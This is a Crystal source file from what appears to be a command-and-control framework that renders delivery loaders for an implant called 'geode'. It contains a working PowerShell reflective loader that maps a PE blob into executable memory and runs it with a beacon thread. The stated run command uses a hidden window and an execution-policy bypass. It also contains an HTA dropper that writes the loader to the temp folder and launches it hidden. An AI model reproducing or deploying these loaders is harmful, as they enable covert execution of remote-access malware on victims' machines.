require "base64"
require "crinja"
require "./models"

module Halite
  # Loader templates are editable Crinja/Jinja text (docs/protocol.md
  # "Loaders"): the base ps1/hta scripts below are seeded into an empty
  # loaders table and can be edited afterwards. The payload rides in through
  # {{ payload.base64 }} (full variable list in LOADER_TEMPLATE_VARIABLES);
  # everything else in the template is ordinary loader logic.
  #
  # Source bodies use LF; render_loader normalises to CRLF on the way out so
  # Windows script hosts (PowerShell 5.1 here-strings in particular) always
  # see their expected line endings, whatever editor saved the template.

  # Base PowerShell loader: maps the embedded PIC blob in this process and
  # keeps the host alive for the beacon thread. The reflective engine is the
  # loader contract from implant/tools/blobtest.c in safe C# so Add-Type
  # compiles it on .NET Framework.
  PS1_SEED = <<-PS1
# geode implant loader - PIC blob embedded from the Halite payload (x64).
# Crinja template: the blob rides in the here-string below; every available
# variable is documented in docs/protocol.md "Loaders".
# The implant executes IN this process: the script maps the blob, applies
# its relocations and calls pic_main, then stays alive so the beacon thread
# can run. Needs Windows PowerShell 5.1+ (Add-Type).
# Run on the target: powershell -nop -w hidden -ExecutionPolicy Bypass -File geode.ps1
$ErrorActionPreference = 'Stop'
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
using System.Threading;

public static class GeodeLoader
{
    private delegate void EntryPoint();

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr VirtualAlloc(IntPtr address, UIntPtr size, uint allocationType, uint protect);

    private static ushort U16(byte[] b, int o) { return (ushort)(b[o] | (b[o + 1] << 8)); }
    private static uint U32(byte[] b, int o) { return (uint)(b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) | (b[o + 3] << 24)); }
    private static ulong U64(byte[] b, int o) { return U32(b, o) | ((ulong)U32(b, o + 4) << 32); }

    public static void Run(byte[] image)
    {
        if (image.Length < 64 || image[0] != (byte)'M' || image[1] != (byte)'Z')
            throw new Exception("not an MZ image");
        int pe = (int)U32(image, 0x3c);
        if (U32(image, pe) != 0x00004550) throw new Exception("missing PE signature");
        int nsec = U16(image, pe + 6);
        int optSize = U16(image, pe + 20);
        int opt = pe + 24;
        if (U16(image, opt) != 0x20b) throw new Exception("expected a PE32+ (x64) image");
        ulong imageBase = U64(image, opt + 24);
        uint entryRva = U32(image, opt + 16);
        uint sizeOfImage = U32(image, opt + 56);
        int secOff = opt + optSize;

        int relocVA = -1;
        int relocSize = 0;
        for (int i = 0; i < nsec; i++)
        {
            int s = secOff + i * 40;
            if (image[s] == (byte)'.' && image[s + 1] == (byte)'r' && image[s + 2] == (byte)'e' &&
                image[s + 3] == (byte)'l' && image[s + 4] == (byte)'o' && image[s + 5] == (byte)'c')
            {
                relocVA = (int)U32(image, s + 12);
                relocSize = (int)U32(image, s + 8);
            }
        }

        // MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE. The allocation is
        // already zero-filled, which is what .bss and section padding need.
        IntPtr baseAddr = VirtualAlloc(IntPtr.Zero, new UIntPtr(sizeOfImage), 0x3000, 0x40);
        if (baseAddr == IntPtr.Zero)
            throw new Exception("VirtualAlloc failed: " + Marshal.GetLastWin32Error());

        for (int i = 0; i < nsec; i++)
        {
            int s = secOff + i * 40;
            uint rawSize = U32(image, s + 16);
            uint rawOff = U32(image, s + 20);
            uint va = U32(image, s + 12);
            if (rawSize != 0 && rawOff + rawSize <= (uint)image.Length)
                Marshal.Copy(image, (int)rawOff, new IntPtr(baseAddr.ToInt64() + va), (int)rawSize);
        }

        long delta = baseAddr.ToInt64() - (long)imageBase;
        if (relocVA >= 0)
        {
            long p = baseAddr.ToInt64() + relocVA;
            long end = p + relocSize;
            while (p + 8 <= end)
            {
                uint pageRva = (uint)Marshal.ReadInt32(new IntPtr(p));
                uint blockSize = (uint)Marshal.ReadInt32(new IntPtr(p + 4));
                if (blockSize < 8 || p + blockSize > end)
                    throw new Exception("truncated relocation block");
                uint count = (blockSize - 8) / 2;
                for (uint i = 0; i < count; i++)
                {
                    ushort entry = (ushort)Marshal.ReadInt16(new IntPtr(p + 8 + i * 2));
                    int type = entry >> 12;
                    long addr = baseAddr.ToInt64() + pageRva + (entry & 0xfff);
                    if (type == 3) // DIR32
                        Marshal.WriteInt32(new IntPtr(addr), Marshal.ReadInt32(new IntPtr(addr)) + (int)delta);
                    else if (type == 10) // DIR64
                        Marshal.WriteInt64(new IntPtr(addr), Marshal.ReadInt64(new IntPtr(addr)) + delta);
                    // type 0 (padding) and anything else: nothing to do.
                }
                p += blockSize;
            }
        }

        EntryPoint entryPoint = (EntryPoint)Marshal.GetDelegateForFunctionPointer(
            new IntPtr(baseAddr.ToInt64() + entryRva), typeof(EntryPoint));
        entryPoint();
        // pic_main spawns the beacon on its own thread and returns: keep the
        // host process alive or the implant dies with this thread.
        Thread.Sleep(Timeout.Infinite);
    }
}
'@
[GeodeLoader]::Run([Convert]::FromBase64String(@'
{{ payload.base64 }}
'@))
PS1

  # Base HTA loader: mshta hosts HTML/JScript, which cannot P/Invoke, so the
  # page writes the PowerShell loader above (embedded verbatim, template
  # placeholders included) to %TEMP% and starts it hidden. '&' and '<' are
  # entity-escaped for the HTML parser and decode back when the page reads
  # the textarea value.
  def self.hta_seed : String
    escaped = PS1_SEED.gsub('&', "&amp;").gsub('<', "&lt;")
    String.build do |io|
      io << "<!DOCTYPE html>\n<html>\n<head>\n"
      io << "<meta charset=\"utf-8\">\n<title>geode loader</title>\n"
      io << "<HTA:APPLICATION ID=\"GeodeLoader\" APPLICATIONNAME=\"geode\" SINGLEINSTANCE=\"yes\" SHOWINTASKBAR=\"no\" BORDER=\"none\" CAPTION=\"no\" SYSMENU=\"no\" WINDOWSTATE=\"minimize\"/>\n"
      io << "<script language=\"JScript\">\n"
      io << "// mshta cannot P/Invoke: materialise the embedded PowerShell\n"
      io << "// loader and let a hidden powershell host run the blob.\n"
      io << "var src = document.getElementById(\"geode-src\").value;\n"
      io << "// A textarea normalises line endings to LF; the PowerShell\n"
      io << "// here-strings want CRLF back.\n"
      io << "src = src.split(\"\\n\").join(\"\\r\\n\");\n"
      io << "var fso = new ActiveXObject(\"Scripting.FileSystemObject\");\n"
      io << "var dir = fso.GetSpecialFolder(2); // temp folder\n"
      io << "var path = fso.BuildPath(dir, \"geode_\" + new Date().getTime() + \"_\" + Math.floor(Math.random() * 1000000000) + \".ps1\");\n"
      io << "var f = fso.CreateTextFile(path, true, false);\n"
      io << "f.Write(src);\n"
      io << "f.Close();\n"
      io << "var shell = new ActiveXObject(\"WScript.Shell\");\n"
      io << "shell.Run('powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File \"' + path + '\"', 0, false);\n"
      io << "window.close();\n"
      io << "</script>\n</head>\n<body>\n"
      io << "<textarea id=\"geode-src\" style=\"display:none\">" << escaped << "</textarea>\n"
      io << "</body>\n</html>\n"
    end
  end

  # The variables a loader template can reference, as {name, description}
  # pairs. Served to the client's template editor so its variable sidebar
  # can never drift from what render_loader actually passes.
  LOADER_TEMPLATE_VARIABLES = [
    {"payload.id", "numeric id of the base payload build"},
    {"payload.name", "download file name of the base payload"},
    {"payload.host", "callback host baked into the blob"},
    {"payload.port", "callback port baked into the blob"},
    {"payload.artifact", "base artifact kind (always \"bin\" for rendering)"},
    {"payload.size", "size of the raw PIC blob in bytes"},
    {"payload.base64", "base64 of the raw PIC blob - the variable loaders embed"},
  ]

  # Renders *loader* around the raw PIC *blob* of *payload*. Full Crinja
  # (Jinja) semantics: autoescape off (templates are script text, not HTML
  # fragments) and the trailing newline preserved (here-string terminators).
  # Raises ArgumentError with the template error when the body does not
  # parse or evaluate.
  def self.render_loader(loader : Loader, payload : Payload, blob : Bytes) : String
    variables = Crinja.variables({
      "payload" => {
        "id"     => payload.id,
        "name"   => payload.name,
        "host"   => payload.host,
        "port"   => payload.port,
        "artifact" => payload.artifact,
        "size"   => blob.size.to_i64,
        "base64" => Base64.strict_encode(blob),
      },
    })
    config = Crinja::Config.new
    config.keep_trailing_newline = true
    config.autoescape = false
    template = loader.body.gsub(/\r\n|\r|\n/, "\r\n")
    Crinja.render(template, variables, config: config)
  rescue ex : Crinja::Error
    raise ArgumentError.new("loader template error: #{ex.message}")
  end

  # Download file name for a rendered loader: the payload's base name with
  # the loader kind as extension (geode.bin + ps1 -> geode.ps1).
  def self.rendered_loader_filename(payload : Payload, loader : Loader) : String
    base = payload.name.empty? ? "geode" : payload.name
    if dot = base.rindex('.')
      base = base[0, dot] unless dot == 0
    end
    "#{base}.#{loader.kind}"
  end
end
